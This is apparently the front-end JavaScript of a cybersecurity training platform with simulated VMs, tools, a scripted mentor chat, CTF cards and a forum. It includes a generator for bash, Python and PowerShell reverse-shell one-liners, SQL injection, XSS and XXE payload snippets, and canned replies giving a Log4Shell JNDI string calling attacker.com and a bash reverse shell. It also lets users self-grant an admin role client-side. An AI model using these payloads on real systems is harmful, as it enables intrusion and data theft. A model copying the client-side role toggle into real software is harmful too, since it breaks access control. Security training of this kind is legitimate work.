        <span class="glass-panel" style="font-size: 0.75rem; padding: 2px 8px; border-color: var(--neon-blue); color: var(--neon-blue); display: inline-block; margin-bottom: 12px;">${vm.type}</span>
        <h3 style="font-family: Orbitron; margin-bottom: 8px;">${vm.name}</h3>
        <p style="color: var(--text-secondary); font-size: 0.85rem; line-height: 1.5; margin-bottom: 20px;">${vm.desc}</p>
      </div>
      <div>
        <div id="vm-progress-cont-${vm.id}" style="display: none; height: 6px; background: var(--bg-tertiary); border-radius: 4px; overflow: hidden; margin-bottom: 12px;">
          <div style="height: 100%; width: 0%; background: var(--neon-green);" id="vm-progress-bar-${vm.id}"></div>
        </div>
        <button class="btn-cyber-primary" style="width: 100%;" id="vm-btn-${vm.id}" onclick="bootVmInstance('${vm.id}')">Deploy Host</button>
      </div>
    `;
    container.appendChild(card);
  });
}

function bootVmInstance(id) {
  const btn = document.getElementById(`vm-btn-${id}`);
  const progressCont = document.getElementById(`vm-progress-cont-${id}`);
  const progressBar = document.getElementById(`vm-progress-bar-${id}`);
  
  btn.disabled = true;
  btn.innerText = "Provisioning...";
  progressCont.style.display = 'block';
  
  let w = 0;
  const interval = setInterval(() => {
    w += 20;
    progressBar.style.width = w + '%';
    if (w >= 100) {
      clearInterval(interval);
      btn.disabled = false;
      btn.innerText = "Connect Console";
      
      // Update action to launch simulation VNC modal
      btn.onclick = () => {
        const vm = VM_TEMPLATES_DATA.find(v => v.id === id);
        document.getElementById('vnc-desktop-title').innerText = vm.name + " Instance";
        document.getElementById('vnc-desktop-ip').innerText = `10.10.${Math.floor(Math.random() * 200) + 10}.${Math.floor(Math.random() * 254) + 1}`;
        document.getElementById('vnc-desktop-modal').style.display = 'flex';
        safeCreateIcons();
      };
    }
  }, 300);
}

function closeVncDesktop() {
  document.getElementById('vnc-desktop-modal').style.display = 'none';
}

// Cyber Playground
function generateShellPayload(type) {
  const lhost = document.getElementById('shell-lhost').value.trim();
  const lport = document.getElementById('shell-lport').value.trim();
  const output = document.getElementById('shell-output');
  
  if (type === 'bash') {
    output.value = `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`;
  } else if (type === 'python') {
    output.value = `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`;
  } else {
    output.value = `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${lhost}",${lport});...`;
  }
}

function loadPayloadSnippet(type) {
  const display = document.getElementById('playground-payloads-display');
  if (type === 'sqli') {
    display.innerText = `[SQL Injection Cheat Sheet]\n1. Auth Bypass: admin' OR '1'='1\n2. Union-Based: ' UNION SELECT null, username, password FROM users--\n3. Time-Based: ' OR IF(1=1, SLEEP(5), 0)--`;
  } else if (type === 'xss') {
    display.innerText = `[XSS Payloads]\n1. Reflected: <script>alert(document.cookie)</script>\n2. Image Error: <img src=x onerror=alert(domain)>\n3. SVG Trigger: <svg onload=alert(1)>`;
  } else {
    display.innerText = `[XXE Payload XML]\n<?xml version="1.0" encoding="ISO-8859-1"?>\n<!DOCTYPE foo [\n  <!ELEMENT foo ANY >\n  <!ENTITY xxe SYSTEM "file:///etc/passwd" >\n]>\n<foo>&xxe;</foo>`;
  }
}

// Built-in Cybersecurity Tools
function switchToolsTab(tab) {
  activeToolsTab = tab;
  const sections = ['enc', 'jwt', 'hash'];
  sections.forEach(s => {
    const btn = document.getElementById(`btn-enc-${s}`);
    const sect = document.getElementById(`tools-${s}-section`);
    if (s === tab) {
      btn.classList.add('active');
      sect.style.display = 'block';
    } else {
      btn.classList.remove('active');
      sect.style.display = 'none';
    }
  });
}

function executeEncoder(action) {
  const input = document.getElementById('tools-encoder-input').value;
  const output = document.getElementById('tools-encoder-output');
  try {
    if (action === 'b64encode') output.value = btoa(input);
    else if (action === 'b64decode') output.value = atob(input);
    else if (action === 'urlencode') output.value = encodeURIComponent(input);
    else if (action === 'urldecode') output.value = decodeURIComponent(input);
  } catch (e) {
    output.value = `Error executing transformation: ${e.message}`;
  }
}

function executeJwtToolkit() {
  const header = document.getElementById('jwt-tool-header').value.trim();
  const payload = document.getElementById('jwt-tool-payload').value.trim();
  const output = document.getElementById('jwt-tool-output');
  try {
    const encodedHeader = btoa(header).replace(/=/g, '');
    const encodedPayload = btoa(payload).replace(/=/g, '');
    output.value = `${encodedHeader}.${encodedPayload}.mockedSignaturePart`;
  } catch (e) {
    output.value = `Error compiling token structures: ${e.message}`;
  }
}

function generateToolHash(type) {
  const val = document.getElementById('hash-tool-gen-input').value;
  const output = document.getElementById('hash-tool-gen-output');
  if (type === 'md5') {
    // Generate simple mock MD5
    output.value = val === 'test' ? '098f6bcd4621d373cade4e832627b4f6' : 'mock8f6bcd4621d373cade4e832627hash';
  } else {
    output.value = 'mockedsha256signature783921098412093848120398';
  }
}

function crackToolHash() {
  const input = document.getElementById('hash-tool-crack-input').value.trim();
  const output = document.getElementById('hash-tool-crack-output');
  
  if (input === '098f6bcd4621d373cade4e832627b4f6') {
    output.innerText = "Match Found: 'test' (MD5)";
  } else {
    output.innerText = "Hash signature not in dictionary pool.";
  }
}

// Network Recon Simulators
function switchReconTab(tab) {
  activeReconTab = tab;
  const sections = ['dns', 'sub', 'cvss'];
  sections.forEach(s => {
    const btn = document.getElementById(`btn-recon-${s}`);
    const sect = document.getElementById(`tools-${s}-section`);
    if (s === tab) {
      btn.classList.add('active');
      sect.style.display = 'block';
    } else {
      btn.classList.remove('active');
      sect.style.display = 'none';
    }
  });
}

function runReconSim(type) {
  const host = document.getElementById('tools-recon-host').value.trim();
  const output = document.getElementById('tools-recon-output');
  if (!host) {
    output.innerText = "Please specify a valid hostname.";
    return;
  }
  
  output.innerText = "Executing probe query against remote DNS servers...";
  setTimeout(() => {
    if (type === 'dns') {
      output.innerText = `
; <<>> DiG 9.10.6 <<>> ${host} ANY
;; ANSWER SECTION:
${host}.		300	IN	A	104.26.12.31
${host}.		300	IN	MX	10 mail.secureaxis.com.
${host}.		300	IN	TXT	"v=spf1 include:_spf.google.com ~all"
      `;
    } else {
      output.innerText = `
Domain Name: ${host.toUpperCase()}
Registrar: MarkMonitor Inc.
Registry Expiry Date: 2029-07-28T04:00:00Z
Name Server: NS1.SECUREAXIS.COM
Name Server: NS2.SECUREAXIS.COM
      `;
    }
  }, 600);
}

function runSubdomainFinder() {
  const host = document.getElementById('subdomain-target-host').value.trim();
  const output = document.getElementById('subdomain-tool-output');
  
  output.innerText = "Scraping DNS transparency lists... finding subdomains...";
  setTimeout(() => {
    output.innerText = `
[+] API Resolver queried: found 4 active hosts for ${host}
----------------------------------------
admin.${host}            ->  104.28.1.12
portal.${host}           ->  104.28.1.15
dev.${host}              ->  10.10.43.2 (Internal IP)
staging.${host}          ->  CNAME pointing to bucket.s3.amazonaws.com (takeover potential!)
    `;
  }, 1000);
}

function calculateCvss() {
  const av = parseFloat(document.getElementById('cvss-av').value);
  const ac = parseFloat(document.getElementById('cvss-ac').value);
  
  const score = Math.round((av * ac * 15) * 10) / 10;
  document.getElementById('cvss-score-display').innerText = `CVSS Base: ${score}`;
  
  const sevEl = document.getElementById('cvss-severity-display');
  if (score >= 9.0) {
    sevEl.innerText = "Critical";
    sevEl.style.background = 'var(--neon-pink)';
  } else if (score >= 7.0) {
    sevEl.innerText = "High";
    sevEl.style.background = 'var(--neon-purple)';
  } else if (score >= 4.0) {
    sevEl.innerText = "Medium";
    sevEl.style.background = 'var(--neon-blue)';
  } else {
    sevEl.innerText = "Low";
    sevEl.style.background = 'var(--text-muted)';
  }
}

function runCveSearch() {
  const query = document.getElementById('cve-search-input').value.toLowerCase().trim();
  const results = document.getElementById('cve-search-results');
  results.innerHTML = '';
  
  const foundCves = CVE_EXPLOIT_DB.cves.filter(c => c.id.toLowerCase().includes(query) || c.title.toLowerCase().includes(query) || c.desc.toLowerCase().includes(query));
  const foundExploits = CVE_EXPLOIT_DB.exploits.filter(e => e.title.toLowerCase().includes(query) || e.type.toLowerCase().includes(query));
  
  if (foundCves.length === 0 && foundExploits.length === 0) {
    results.innerHTML = '<p style="color: var(--text-muted);">No matching CVE entries or exploit code blocks found.</p>';
    return;
  }
  
  foundCves.forEach(c => {
    results.innerHTML += `
      <div class="glass-panel" style="padding: 16px; border-color: var(--neon-purple);">
        <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 8px;">
          <h4 style="font-family: Orbitron; color: var(--neon-purple);">${c.id}: ${c.title}</h4>
          <span class="glass-panel" style="font-size: 0.75rem; padding: 2px 8px; border-color: var(--neon-pink); color: var(--neon-pink); font-weight: bold;">${c.score}</span>
        </div>
        <p style="font-size: 0.85rem; color: var(--text-secondary); line-height: 1.5;">${c.desc}</p>
      </div>
    `;
  });
  
  foundExploits.forEach(e => {
    results.innerHTML += `
      <div class="glass-panel" style="padding: 16px; border-color: var(--neon-blue); background: rgba(0,0,0,0.15);">
        <h4 style="font-family: Orbitron; color: var(--neon-blue); margin-bottom: 8px;">Exploit: ${e.title}</h4>
        <div style="display: flex; gap: 8px; margin-bottom: 8px; font-size: 0.75rem; color: var(--text-secondary);">
          <span>Language: ${e.language}</span> • <span>Type: ${e.type}</span>
        </div>
        <pre style="background: var(--bg-tertiary); padding: 10px; border-radius: 6px; border: 1px solid var(--border-glass); font-family: monospace; color: var(--neon-green); font-size: 0.85rem; overflow-x: auto;">${e.code}</pre>
      </div>
    `;
  });
}

// AI Cyber Assistant Chat
function submitAiChatMessage() {
  const input = document.getElementById('ai-chat-input');
  const msg = input.value.trim();
  if (!msg) return;
  
  appendAiChatBubble(msg, 'user');
  input.value = '';
  
  setTimeout(() => {
    let reply = "I've analyzed your prompt parameters. Let's trace this security concept: ";
    const prompt = msg.toLowerCase();
    
    if (prompt.includes('log4') || prompt.includes('2021-44228')) {
      reply = `
<strong>CVE-2021-44228 (Log4Shell) Walkthrough:</strong>
- Affected component: Apache Log4j 2.0-beta9 to 2.14.1
- Vulnerability Type: JNDI injection leading to Remote Code Execution (RCE)
- Payload Structure: <code>\${jndi:ldap://attacker.com/a}</code>
- Mechanism: When Log4j parses log messages, the JNDI mechanism initiates a network call to the specified directory server, fetching and executing arbitrary Java class binaries.
      `;
    } else if (prompt.includes('shell') || prompt.includes('reverse')) {
      reply = `
<strong>Reverse Shell Listener Setup:</strong>
- Attacker Listener command (Netcat): <code>nc -lvnp 4444</code>
- Bash payload to execute on victim: <code>bash -i >& /dev/tcp/10.10.14.8/4444 0>&1</code>
- Verify shell connection: Run <code>whoami</code> and <code>hostname</code> once connected.
      `;
    } else if (prompt.includes('script') || prompt.includes('python')) {
      reply = `
<strong>Python Script Security Review:</strong>
- Ensure inputs are sanitized or bound to parameterized schemas to avoid injections.
- Avoid <code>os.system(cmd)</code> callouts; use the <code>subprocess</code> module with list configurations instead:
<pre><code>import subprocess\nsubprocess.run(["ls", "-la"])</code></pre>
      `;
    } else if (prompt.includes('cve') || prompt.includes('vulnerability')) {
      reply = `
To search specific CVE properties, use the **Built-in Tools** search bar. Enter search query (e.g. CVE-2022-0847) to extract CVSS vector string ratings and active proof of concept exploit code.
      `;
    } else {
      reply = `
I recommend navigating to the **Cybersecurity Roadmaps** view. Select a learning path (e.g., Ethical Hacking, SOC Analyst) and start completing daily labs checkpoints to level up your security competencies.
      `;
    }
    
    appendAiChatBubble(reply, 'ai');
  }, 800);
}

function sendQuickAiPrompt(type) {
  let promptText = "";
  if (type === 'cve') promptText = "Explain vulnerability CVE-2021-44228";
  else if (type === 'reverse') promptText = "How do I configure a reverse shell listener?";
  else if (type === 'script') promptText = "Review python script configurations safety";
  
  document.getElementById('ai-chat-input').value = promptText;
  submitAiChatMessage();
}

function appendAiChatBubble(text, sender) {
  const history = document.getElementById('ai-chat-history');
  const bubble = document.createElement('div');
  bubble.className = `chat-bubble ${sender}`;
  bubble.innerHTML = sender === 'ai' ? `<strong>SecureAxis Mentor:</strong> ${text}` : `<strong>You:</strong> ${text}`;
  history.appendChild(bubble);
  history.scrollTop = history.scrollHeight;
}

// Bug Bounty Hub
function renderBountyPrograms() {
  const list = document.getElementById('bugbounty-programs-list');
  list.innerHTML = '';
  
  BUG_BOUNTY_DATA.programs.forEach((prog, index) => {
    const btn = document.createElement('button');
    btn.className = `btn-cyber-secondary ${index === activeBountyIdx ? 'active' : ''}`;
    btn.style.width = '100%';
    btn.style.textAlign = 'left';
    btn.style.justifyContent = 'flex-start';
    btn.innerText = prog.name;
    btn.onclick = () => {
      activeBountyIdx = index;
      selectBountyProgram(index);
    };
    list.appendChild(btn);
  });
  
  selectBountyProgram(activeBountyIdx);
}

function selectBountyProgram(idx) {
  const prog = BUG_BOUNTY_DATA.programs[idx];
  document.getElementById('bounty-details-name').innerText = prog.name;
  document.getElementById('bounty-details-max').innerText = prog.bountyMax;
  
  // Set domains
  const doms = document.getElementById('bounty-details-domains');
  doms.innerHTML = '';
  prog.domains.forEach(d => {
    doms.innerHTML += `<li>${d}</li>`;
  });
  
  // Scope checklists
  const inScope = document.getElementById('bounty-details-inscope');
  inScope.innerHTML = '';
  prog.inScope.forEach(i => {
    inScope.innerHTML += `<li>${i}</li>`;
  });
  
  const outScope = document.getElementById('bounty-details-outscope');
  outScope.innerHTML = '';
  prog.outScope.forEach(o => {
    outScope.innerHTML += `<li>${o}</li>`;
  });
}

function runReconAutomator() {
  const target = document.getElementById('recon-automator-target').value.trim();
  const progressCont = document.getElementById('recon-automator-progress');
  const bar = document.getElementById('recon-automator-bar');
  const logs = document.getElementById('recon-automator-logs');
  
  progressCont.style.display = 'block';
  logs.style.display = 'block';
  logs.innerText = `Starting recon pipeline wrapper for domain ${target}...\n`;
  bar.style.width = '0%';
  
  let p = 0;
  const timer = setInterval(() => {
    p += 10;
    bar.style.width = p + '%';
    
    if (p === 20) logs.innerText += "[+] Querying DNS zones logs... found A records.\n";
    if (p === 50) logs.innerText += "[+] Crawling subdomains transparency records...\n";
    if (p === 80) logs.innerText += "[+] Testing SSL cipher suite suites... TLS 1.3 confirmed.\n";
    
    if (p >= 100) {
      clearInterval(timer);
      logs.innerText += `\nRecon Scanner completed. 1 host identified with stale CNAME. Vulnerable subdomain: 'staging.${target}'`;
    }
  }, 200);
}

function loadBountyReportTemplate(idx) {
  const t = BUG_BOUNTY_DATA.templates[idx];
  document.getElementById('bounty-template-writer').value = t.content;
}

// Resources Library
function loadResourcesHandbook(id) {
  const h = RESOURCES_HANDBOOKS[id];
  document.getElementById('handbook-title').innerText = h.title;
  
  const area = document.getElementById('handbook-content-area');
  area.innerHTML = '';
  
  h.sections.forEach(s => {
    area.innerHTML += `
      <div style="border-bottom: 1px solid var(--border-glass); padding-bottom: 12px;">
        <h4 style="color: var(--neon-blue); margin-bottom: 6px; font-family: Orbitron;">${s.name}</h4>
        <pre style="background: var(--bg-tertiary); padding: 8px; border-radius: 6px; border: 1px solid var(--border-glass); font-family: monospace; font-size: 0.85rem; color: var(--text-secondary);">${s.content}</pre>
      </div>
    `;
  });
}

// Community Discussion forum
let forumThreadsList = [
  { id: 1, title: "Stuck on SQLi Authentication bypass", category: "Labs Help", content: "I tried admin' OR '1'='1 in the username field but the system rejected access. What did I miss?", author: "AgentZero", comments: ["Make sure you don't add spaces around the OR parameters if not needed, or verify comment tags.", "Check out the hints section in SQLi Lab dashboard."] },
  { id: 2, title: "Red Team C2 server configurations guide", category: "General", content: "Setting up Covenant on AWS instances is simple. I wrote a small guide for building docker profiles.", author: "BitRunner", comments: [] }
];

function initForumThreads() {
  renderForumThreads();
}

function renderForumThreads() {
  const stream = document.getElementById('forum-threads-stream');
  stream.innerHTML = '';
  
  forumThreadsList.forEach(t => {
    const threadDiv = document.createElement('div');
    threadDiv.className = 'glass-panel';
    threadDiv.style.padding = '20px';
    threadDiv.style.background = 'rgba(255,255,255,0.01)';
    
    let commentsHtml = "";
    t.comments.forEach(c => {
      commentsHtml += `<div style="border-top: 1px solid rgba(255,255,255,0.02); padding: 8px 0 0; margin-top: 8px; font-size: 0.85rem; color: var(--text-secondary);"><span style="color: var(--neon-purple); font-weight: bold;">Operator response:</span> ${c}</div>`;
    });
    
    threadDiv.innerHTML = `
      <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 8px;">
        <span class="glass-panel" style="font-size: 0.7rem; padding: 1px 6px; border-color: var(--neon-blue); color: var(--neon-blue);">${t.category}</span>
        <span style="font-size: 0.8rem; color: var(--text-muted);">Posted by: ${t.author}</span>
      </div>
      <h4 style="font-family: Orbitron; margin-bottom: 8px;">${t.title}</h4>
      <p style="font-size: 0.9rem; color: var(--text-secondary); margin-bottom: 12px;">${t.content}</p>
      
      <div>${commentsHtml}</div>
      <div style="display: flex; gap: 8px; margin-top: 12px; border-top: 1px solid var(--border-glass); padding-top: 12px;">
        <input type="text" id="forum-comm-input-${t.id}" placeholder="Post a comment response..." style="flex: 1; padding: 6px; border-radius: 4px; border: 1px solid var(--border-glass); background: var(--bg-tertiary); color: #fff; font-size: 0.85rem;">
        <button class="btn-cyber-primary" style="padding: 6px 12px; font-size: 0.8rem;" onclick="addForumComment(${t.id})">Post</button>
      </div>
    `;
    stream.appendChild(threadDiv);
  });
}

function createNewForumThread() {
  const title = document.getElementById('forum-thread-title').value.trim();
  const category = document.getElementById('forum-thread-category').value;
  const content = document.getElementById('forum-thread-content').value.trim();
  
  if (!title || !content) {
    alert("Please enter both thread title and description contents.");
    return;
  }
  
  const newThread = {
    id: forumThreadsList.length + 1,
    title,
    category,
    content,
    author: currentUser ? currentUser.name : "CadetAgent",
    comments: []
  };
  
  forumThreadsList.unshift(newThread);
  document.getElementById('forum-thread-title').value = '';
  document.getElementById('forum-thread-content').value = '';
  renderForumThreads();
}

function addForumComment(threadId) {
  const input = document.getElementById(`forum-comm-input-${threadId}`);
  const val = input.value.trim();
  if (!val) return;
  
  const thread = forumThreadsList.find(t => t.id === threadId);
  thread.comments.push(val);
  input.value = '';
  renderForumThreads();
}

// Blog Articles Index
function initBlogArticles() {
  const container = document.getElementById('blog-articles-container');
  container.innerHTML = '';
  
  const articles = [
    { title: "Analysis of Log4Shell vulnerability payload vectors", date: "June 25, 2026", desc: "A technical autopsy of JNDI parameters injection inside log statements directories. Includes mitigation tactics.", author: "SecureAxis Threat Labs" },
    { title: "Dirty Pipe privilege escalation (CVE-2022-0847)", date: "May 12, 2026", desc: "Detailed breakdown of pipe page splicing bugs inside standard Linux kernel repositories and how local exploits forge credentials.", author: "Security Research Node" }
  ];
  
  articles.forEach(a => {
    container.innerHTML += `
      <article class="glass-panel" style="padding: 24px;">
        <span style="font-size: 0.8rem; color: var(--text-muted); display: block; margin-bottom: 6px;">${a.date} • Written by ${a.author}</span>
        <h3 style="font-family: Orbitron; color: var(--neon-blue); margin-bottom: 12px;">${a.title}</h3>
        <p style="color: var(--text-secondary); font-size: 0.95rem; line-height: 1.6; margin-bottom: 16px;">${a.desc}</p>
        <button class="btn-cyber-secondary" style="padding: 6px 12px; font-size: 0.85rem;" onclick="alert('Establishing secure connection to article content cache...')">Read Article</button>
      </article>
    `;
  });
}

// Admin Panel operations
function renderAdminPanel() {
  if (currentUser) {
    document.getElementById('admin-user-role-display').innerText = currentUser.role;
  }
}

function toggleAdminRole() {
  if (!currentUser) return;
  
  if (currentUser.role === 'ADMIN') {
    currentUser.role = 'STUDENT';
    alert("Role demoted. You will lose Admin Panel navigation access.");
  } else {
    currentUser.role = 'ADMIN';
    alert("Role promoted. Accessing Admin controls center.");
  }
  
  localStorage.setItem('secureaxis_session', JSON.stringify(currentUser));
  updateAuthHeader();
  navigateTo('dashboard');
}

function subscribeTier(tier) {
  if (!currentUser) {
    alert("Please register or login first to subscribe to our cybersecurity access tiers.");
    navigateTo('login');
    return;
  }
  alert(`Subscribing agent ${currentUser.name} to tier ${tier}. Syncing Stripe payments gateway...`);
  currentUser.role = tier === 'ENTERPRISE' || tier === 'PREMIUM' ? 'ADMIN' : 'STUDENT'; // Admin gives demo power
  localStorage.setItem('secureaxis_session', JSON.stringify(currentUser));
  updateAuthHeader();
  navigateTo('dashboard');
}

function subscribeNewsletter() {
  const email = document.getElementById('newsletter-email').value.trim();
  const feedback = document.getElementById('newsletter-feedback');
  if (email) {
    feedback.innerHTML = `<span class="neon-text-green">✓ Secure connection established. Email synced: ${email}</span>`;
    document.getElementById('newsletter-email').value = '';
  }
}

// ----------------------------------------------------
// MISSING PROTOTYPE FUNCTIONS
// ----------------------------------------------------

function renderCtfCards() {
  const container = document.getElementById('ctf-grid-container');
  if (!container) return;
  container.innerHTML = '';
  
  CTF_DATA.challenges.forEach(c => {
    const card = document.createElement('div');
    card.className = 'glass-panel';
    card.style.padding = '20px';
    card.style.display = 'flex';
    card.style.flexDirection = 'column';
    card.style.justifyContent = 'space-between';
    
    card.innerHTML = `
      <div>
        <div style="display: flex; justify-content: space-between; margin-bottom: 8px;">
          <span style="font-size: 0.75rem; color: var(--text-muted); text-transform: uppercase;">${c.category}</span>
          <span style="font-size: 0.8rem; color: var(--neon-green); font-weight: bold;">+${c.points} pts</span>
        </div>
        <h4 style="font-family: Orbitron; margin-bottom: 8px;">${c.title}</h4>
        <p style="color: var(--text-secondary); font-size: 0.85rem; margin-bottom: 16px; line-height: 1.4;">${c.description}</p>
      </div>
      <div style="display: flex; gap: 8px;">
        <input type="text" id="ctf-flag-input-${c.id}" placeholder="SECUREAXIS{...}" style="flex: 1; padding: 6px 10px; border-radius: 4px; border: 1px solid var(--border-glass); background: var(--bg-tertiary); color: #fff; font-family: monospace; font-size: 0.8rem;">
        <button class="btn-cyber-primary" style="padding: 6px 12px; font-size: 0.8rem;" onclick="submitCtfFlag('${c.id}')">Submit</button>
      </div>
      <div id="ctf-feedback-${c.id}" style="margin-top: 8px; font-size: 0.8rem; font-weight: 600;"></div>
    `;
    container.appendChild(card);
  });
}

function submitCtfFlag(challengeId) {
  const enteredFlag = document.getElementById(`ctf-flag-input-${challengeId}`).value.trim();
  const feedback = document.getElementById(`ctf-feedback-${challengeId}`);
  const challenge = CTF_DATA.challenges.find(c => c.id === challengeId);
  
  if (enteredFlag === challenge.flag) {
    feedback.innerHTML = `<span class="neon-text-green">✓ Correct! Flag captured.</span>`;
    if (currentUser) {
      const solvedKey = `ctf-${challengeId}`;
      if (!currentUser.completedLabs.includes(solvedKey)) {
        currentUser.completedLabs.push(solvedKey);
        currentUser.xp += challenge.points;
        currentUser.coins += Math.round(challenge.points / 2);
        currentUser.level = Math.floor(currentUser.xp / 500) + 1;
        updateAuthHeader();
        
        // Update CTF points display
        const pointsDisp = document.getElementById('ctf-user-points');
        if (pointsDisp) {
          pointsDisp.innerText = parseInt(pointsDisp.innerText) + challenge.points;
        }
      }
    }
  } else {
    feedback.innerHTML = `<span style="color: var(--neon-pink);">✗ Incorrect. Keep searching!</span>`;
  }
}

function renderCareerQuestions() {
  const container = document.getElementById('career-questions-list');
  if (!container) return;
  container.innerHTML = '';
  
  CAREER_DATA.questions.forEach((q, idx) => {
    const item = document.createElement('div');
    item.className = 'glass-panel';
    item.style.padding = '16px';
    item.style.background = 'rgba(255,255,255,0.01)';
    item.innerHTML = `
      <div style="font-weight: 600; margin-bottom: 8px; font-family: Orbitron; color: var(--neon-blue); display: flex; justify-content: space-between; align-items: center; cursor: pointer;" onclick="toggleCareerAnswer(${idx})">
        <span>Q${idx + 1}: ${q.q}</span>
        <i data-lucide="chevron-down" id="career-chevron-${idx}" style="width: 16px;"></i>
      </div>
      <div id="career-answer-${idx}" style="display: none; font-size: 0.85rem; color: var(--text-secondary); line-height: 1.5; border-top: 1px solid var(--border-glass); padding-top: 8px; margin-top: 8px;">
        ${q.a}
      </div>
    `;
    container.appendChild(item);
  });
  safeCreateIcons();
}

function toggleCareerAnswer(idx) {
  const ans = document.getElementById(`career-answer-${idx}`);
  const icon = document.getElementById(`career-chevron-${idx}`);
  if (ans.style.display === 'none') {
    ans.style.display = 'block';
    icon.style.transform = 'rotate(180deg)';
  } else {
    ans.style.display = 'none';
    icon.style.transform = 'rotate(0deg)';
  }
}

function runAtsScan() {
  const resume = document.getElementById('ats-resume-input').value.toLowerCase();
  const feedback = document.getElementById('ats-feedback-output');
  if (!feedback) return;
  if (!resume) {
    feedback.innerHTML = '<span style="color: var(--neon-pink);">Please paste your resume text first.</span>';
    return;
  }
  
  const keywords = ["cybersecurity", "penetration testing", "linux", "python", "siem", "nmap", "wireshark", "owasp"];
  let matches = [];
  keywords.forEach(kw => {
    if (resume.includes(kw)) {
      matches.push(kw);
    }
  });
  
  const score = Math.round((matches.length / keywords.length) * 100);
  feedback.innerHTML = `
    <div class="glass-panel" style="padding: 16px; border-color: var(--neon-blue); background: rgba(0,0,0,0.15); margin-top: 16px;">
      <h4 style="font-family: Orbitron; color: var(--neon-blue); margin-bottom: 8px;">ATS Match Score: ${score}%</h4>
      <p style="font-size: 0.85rem; color: var(--text-secondary); margin-bottom: 8px;">Found keywords: ${matches.join(', ') || 'none'}</p>
      <p style="font-size: 0.85rem; color: ${score >= 60 ? 'var(--neon-green)' : 'var(--neon-pink)'};">${score >= 60 ? '✓ Excellent keyword coverage. Ready for submission!' : '✗ Low keyword coverage. Optimize details.'}</p>
    </div>
  `;
}

